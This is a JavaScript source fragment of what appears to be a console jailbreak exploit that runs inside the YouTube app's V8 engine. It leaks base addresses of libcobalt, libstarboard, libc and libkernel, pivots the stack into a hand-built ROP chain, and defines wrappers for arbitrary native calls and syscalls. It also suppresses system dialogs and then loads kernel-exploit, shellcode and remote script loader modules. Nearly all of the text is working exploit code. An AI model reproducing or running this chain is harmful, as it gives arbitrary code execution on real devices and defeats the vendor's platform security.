            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));
            
            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));
            
            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
            
        } else if (cbn === "06170617") {
            Y2_VERSION = "01.009.253 (min fw 13.40)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_1340;
            ROP = ROP_1340;

            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));
            
            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));
            
            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));

        } else if (cbn === "07090907") {
            Y2_VERSION = "01.009.371 (min fw 13.60)";
            await log("Youtube " + Y2_VERSION + " detected");
            Y2_OFFSET = Y2_OFFSET_1360;
            ROP = ROP_1360;

            libcobalt_base = read64(stack_addr + 0x8n) - Y2_OFFSET.LIBCOBALT_LEAK;
            await log("libcobalt_base @ " + toHex(libcobalt_base));

            libstarboard_base = read64(libcobalt_base + Y2_OFFSET.LIBSTARBOARD_LEAK1) - Y2_OFFSET.LIBSTARBOARD_LEAK2;
            await log("libstarboard_base @ " + toHex(libstarboard_base));

            libc_base = read64(libstarboard_base + Y2_OFFSET.LIBC_LEAK1) - Y2_OFFSET.LIBC_LEAK2;
            await log("libc_base @ " + toHex(libc_base));
        } else {
            throw new Error("UNSUPPORTED YOUTUBE VERSION");
        }
        
        const rop_chain_addr = get_backing_store(rop_chain);
        await log("ROP chain @ " + toHex(rop_chain_addr));
        
        // Fake bytecode for r14 register
        fake_bc[0] = 0xABn; // Return opcode - keeps interpreter happy
        const fake_bc_addr = get_backing_store(fake_bc);
        //await log("Fake bytecode @ " + toHex(fake_bc_addr));
        
        const fake_frame_backing = get_backing_store(fake_frame);
        
        // This sets the r14 register which V8 expects to point to bytecode
        write64(fake_frame_backing + 0x21n, fake_bc_addr);
        
        return_value_addr = get_backing_store(return_value_buf);
        //await log("return_value_addr @ " + toHex(return_value_addr));

        const fake_frame_addr = addrof(fake_frame);
        // Pivot RSP
        write64(fake_frame_addr + 0x9n, ROP.pop_rsp); // pop rsp ; ret
        write64(fake_frame_addr + 0x9n + Y2_OFFSET.RSP_OFFSET, rop_chain_addr);
        
        await log("fake_frame_addr @ " + toHex(fake_frame_addr));
        
        call_rop = function(address, rax = 0x0n, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            let rop_i = 0;
            
            // Syscall number
            rop_chain[rop_i++] = ROP.pop_rax; // pop rax ; ret
            rop_chain[rop_i++] = rax;
            
            // Setup arguments
            rop_chain[rop_i++] = ROP.pop_rdi; // pop rdi ; ret
            rop_chain[rop_i++] = arg1;
            rop_chain[rop_i++] = ROP.pop_rsi; // pop rsi ; ret
            rop_chain[rop_i++] = arg2;
            rop_chain[rop_i++] = ROP.pop_rdx; // pop rdx ; ret
            rop_chain[rop_i++] = arg3;
            rop_chain[rop_i++] = ROP.pop_rcx; // pop rcx ; ret
            rop_chain[rop_i++] = arg4;
            rop_chain[rop_i++] = ROP.pop_r8; // pop r8 ; ret
            rop_chain[rop_i++] = arg5;
            rop_chain[rop_i++] = ROP.pop_r9; // pop r9 ; ret
            rop_chain[rop_i++] = arg6;

            // Call function
            rop_chain[rop_i++] = address; 
            
            // Store return value to return_value_addr
            rop_chain[rop_i++] = ROP.pop_rdi; // pop rdi ; ret
            rop_chain[rop_i++] = return_value_addr;
            rop_chain[rop_i++] = ROP.mov_qword_rdi_rax; // mov qword [rdi], rax ; ret
            
            // Return safe tagged value to JavaScript
            rop_chain[rop_i++] = ROP.mov_rax_0x200000000; // mov rax, 0x200000000 ; ret

            rop_chain[rop_i++] = ROP.pop_rbp; // pop rbp ; ret ;
            rop_chain[rop_i++] = saved_fp;
            
            rop_chain[rop_i++] = ROP.mov_rsp_rbp; // mov rsp, rbp ; pop rbp ; ret
            
            return pwn(fake_frame);
        }
        
        call = function(address, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {                    
            // GC friendly
            // Get new bytecode_addr each time
            const bc_start = get_bytecode_addr() + 0x36n;
            
            write64(bc_start, 0xAB0025n);
            
            saved_fp = addrof(call_rop(address, 0x0n, arg1, arg2, arg3, arg4, arg5, arg6)) + 0x1n;
            
            write64(bc_start, 0xAB00260325n); //Ldar 0x3, Star fp, Return
            
            call_rop(address, 0x0n, arg1, arg2, arg3, arg4, arg5, arg6);
            
            return return_value_buf[0];
        }
        
        await log("ROP test, should see 0x0000000200000000");
        
        rop_test = call(ROP.mov_rax_0x200000000);
        await log(toHex(rop_test));
        
        if (rop_test !== 0x200000000n) {
            await log("ERROR: ROP test failed");
            throw new Error("ROP test failed");
        }

        // https://github.com/shahrilnet/remote_lua_loader/blob/22a03e38b6e8f13e2e379f7c5036767c14162ff3/savedata/syscall.lua#L42
        const sceKernelGetModuleInfoFromAddr_addr = read64(Y2_OFFSET.sceKernelGetModuleInfoFromAddr);
        
        //gettimeofday plt
        //0x113B18
        const gettimeofday_addr = read64(Y2_OFFSET.gettimeofday);
        //await log("gettimeofday_addr @: " + toHex(gettimeofday_addr));
        
        const mod_info = malloc(0x300);
        //await log("mod_info buffer @ " + toHex(mod_info));
        
        const SEGMENTS_OFFSET = 0x160n;
        
        ret = call(sceKernelGetModuleInfoFromAddr_addr, gettimeofday_addr, 0x1n, mod_info);
        //await log("sceKernelGetModuleInfoFromAddr returned: " + toHex(ret));

        if (ret !== 0x0n) {
            await log("ERROR: sceKernelGetModuleInfoFromAddr failed: " + toHex(ret));
            throw new Error("sceKernelGetModuleInfoFromAddr failed");
        }
        
        libkernel_base = read64(mod_info + SEGMENTS_OFFSET);
        //await log("libkernel_base @ " + toHex(libkernel_base));

        syscall_wrapper = gettimeofday_addr + 0x7n;
        //await log("syscall_wrapper @ " + toHex(syscall_wrapper));
        
        syscall = function(syscall_num, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            if(syscall_num === undefined) {
                throw new Error("ERROR: syscall not defined");
            }
            // GC friendly
            // Get new bytecode_addr each time
            const bc_start = get_bytecode_addr() + 0x36n;
            
            write64(bc_start, 0xAB0025n);
            saved_fp = addrof(call_rop(syscall_wrapper, syscall_num, arg1, arg2, arg3, arg4, arg5, arg6)) + 0x1n;
            
            write64(bc_start, 0xAB00260325n);
            call_rop(syscall_wrapper, syscall_num, arg1, arg2, arg3, arg4, arg5, arg6);
            
            return return_value_buf[0];
        }
        
        libc_strerror = Y2_OFFSET.libc_strerror;
        libc_error = Y2_OFFSET.libc_error;
        
        Thrd_create = Y2_OFFSET.Thrd_create;
        Thrd_join = Y2_OFFSET.Thrd_join;
        
        await load_localscript('misc.js');
        await checkLogServer();

        if (Y2_OFFSET === Y2_OFFSET_403) {
            // Thanks ufm42 for better implementation
            await log("Disabling PSN dialog and YouTube splash...");
    
            const window_addr = addrof(window);
            //await log("window_addr: " + toHex(window_addr));
            
            const wrapper_private_addr = read64(window_addr + 0x20n);
            //await log("wrapper_private_addr: " + toHex(wrapper_private_addr));
            
            const isolate_addr = read64(wrapper_private_addr + 0x8n);
            //await log("isolate_addr: " + toHex(isolate_addr));
            
            const splash_screen_dom_window_addr = read64(wrapper_private_addr + 0x10n);
            //await log("splash_screen_dom_window_addr: " + toHex(splash_screen_dom_window_addr));
            
            const navigator_addr = read64(splash_screen_dom_window_addr + 0xC0n);
            //await log("navigator_addr: " + toHex(navigator_addr));
            
            const maybe_freeze_callback_addr = read64(navigator_addr + 0xB0n);
            //await log("maybe_freeze_callback_addr: " + toHex(maybe_freeze_callback_addr));
            
            const browser_module_addr = read64(maybe_freeze_callback_addr + 0x30n);
            //await log("browser_module_addr: " + toHex(browser_module_addr));
            
            const main_web_module_addr = read64(browser_module_addr + 0x678n);
            //await log("main_web_module_addr: " + toHex(main_web_module_addr));
            
            const main_web_module_impl_addr = read64(main_web_module_addr + 0x18n);
            //await log("main_web_module_impl_addr: " + toHex(main_web_module_impl_addr));
            
            const main_dom_window_addr = read64(main_web_module_impl_addr + 0x230n);
            //await log("main_dom_window_addr: " + toHex(main_dom_window_addr));
            
            const splash_screen_addr = read64(browser_module_addr + 0x898n);
            //await log("splash_screen_addr: " + toHex(splash_screen_addr));
            
            const splash_screen_web_module_addr = read64(splash_screen_addr + 0x20n);
            //await log("splash_screen_web_module_addr: " + toHex(splash_screen_web_module_addr));
            
            const splash_screen_web_module_impl_addr = read64(splash_screen_web_module_addr + 0x18n);
            //await log("splash_screen_web_module_impl_addr: " + toHex(splash_screen_web_module_impl_addr));
    
            await log("Disabling YouTube splash screen...");
            const main_web_module_generation_addr = browser_module_addr + 0xB08n;
            write32(main_web_module_generation_addr, 0xFFFFFFFFn);
            await log("YT splash disabled!");
    
            await log("Disabling PSN popup...");
            
            call(read64(Y2_OFFSET.sceMsgDialogTerminate));
                    
            // Disable "no internet connection" retry timer
            const on_error_retry_timer_addr = browser_module_addr + 0x960n;
            //await log("on_error_retry_timer_addr: " + toHex(on_error_retry_timer_addr));
            
            const is_running_addr = on_error_retry_timer_addr + 0x60n;
            //await log("is_running_addr: " + toHex(is_running_addr));
            
            // Set is_running to 1 (true)
            write8(is_running_addr, 0x1n);
            
            await log("PSN popup disabled!");
            
        } else {
            
            // This is voodoo hack
            await log("Disabling PSN and no internet popup...");
            
            const sceMsgDialogTerminate   = read64(Y2_OFFSET.sceMsgDialogTerminate);
            const sceErrorDialogTerminate = read64(Y2_OFFSET.sceErrorDialogTerminate);
            
            const timespec = malloc(0x10);
            write64(timespec,      0n);       // tv_sec  = 0
            write64(timespec + 8n, 1000000n); // tv_nsec = 1ms
                        
            while (call(sceMsgDialogTerminate) !== 0n) {
                call(sceErrorDialogTerminate);
                syscall(SYSCALL.nanosleep, timespec);
            }
            
            await log("Popup disabled!");
        }
        
        
        FW_VERSION = get_fwversion();
        TITLE_ID = get_title_id();
        
        send_notification(version_string + "\nFW : " + FW_VERSION + "\nTitle ID : " + TITLE_ID + "\nAppVer : " + Y2_VERSION);
        await log("FW detected : " + FW_VERSION);
        await log("Title ID detected : " + TITLE_ID);
        await log("AppVer detected : " + Y2_VERSION);
        
        await log("libkernel_base @ " + toHex(libkernel_base));

        await load_localscript('kernel.js');
        await load_localscript('aioshellcode.js');
        
        ////////////////////
        // MAIN EXECUTION //
        ////////////////////

        await load_localscript('remotejsloader.js'); 

        
    } catch (e) {                
        await log('EXCEPTION: ' + e.message);
        await log(e.stack);
    }
    
})();
